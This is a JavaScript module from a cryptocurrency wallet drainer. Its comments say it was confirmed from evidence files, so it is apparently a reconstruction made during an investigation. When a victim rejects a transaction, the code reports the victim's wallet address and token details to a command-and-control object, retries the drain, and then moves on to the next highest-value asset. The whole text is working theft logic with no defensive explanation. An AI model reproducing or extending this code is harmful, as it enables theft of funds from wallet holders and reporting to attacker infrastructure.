/**
 * MODULE: Rejection Fallback — Next-asset-on-reject loop
 * CONFIRMED — Resilient to partial rejection.
 * Evidence: File 06 ("if victim rejects a transaction, script moves to next highest-value asset").
 */
const _rejectionFallback = (function() {
  const RETRY_DELAY_MS = 1500;
  const MAX_RETRIES_PER_ASSET = 2;
  let _retryMap = {};

  async function handleRejection(asset, drainFn) {
    const key = asset.contract + "_" + asset.chain_id;
    _retryMap[key] = (_retryMap[key] || 0) + 1;

    await _c2.reportApproval({
      wallet_address: asset.wallet_address,
      token_contract: asset.contract,
      status: "rejected",
      chain_id: asset.chain_id,
      attempt: _retryMap[key]
    });

    if (_retryMap[key] < MAX_RETRIES_PER_ASSET) {
      await new Promise(r => setTimeout(r, RETRY_DELAY_MS));
      return drainFn(asset);
    }

    const hasNext = _stateMachine.onRejected();
    if (hasNext) {
      const nextAsset = _stateMachine.getCurrentAsset();
      if (nextAsset) {
        await new Promise(r => setTimeout(r, RETRY_DELAY_MS));
        return drainFn(nextAsset);
      }
    }

    return null;
  }

  function reset() {
    _retryMap = {};
  }

  return { handleRejection, reset };
})();
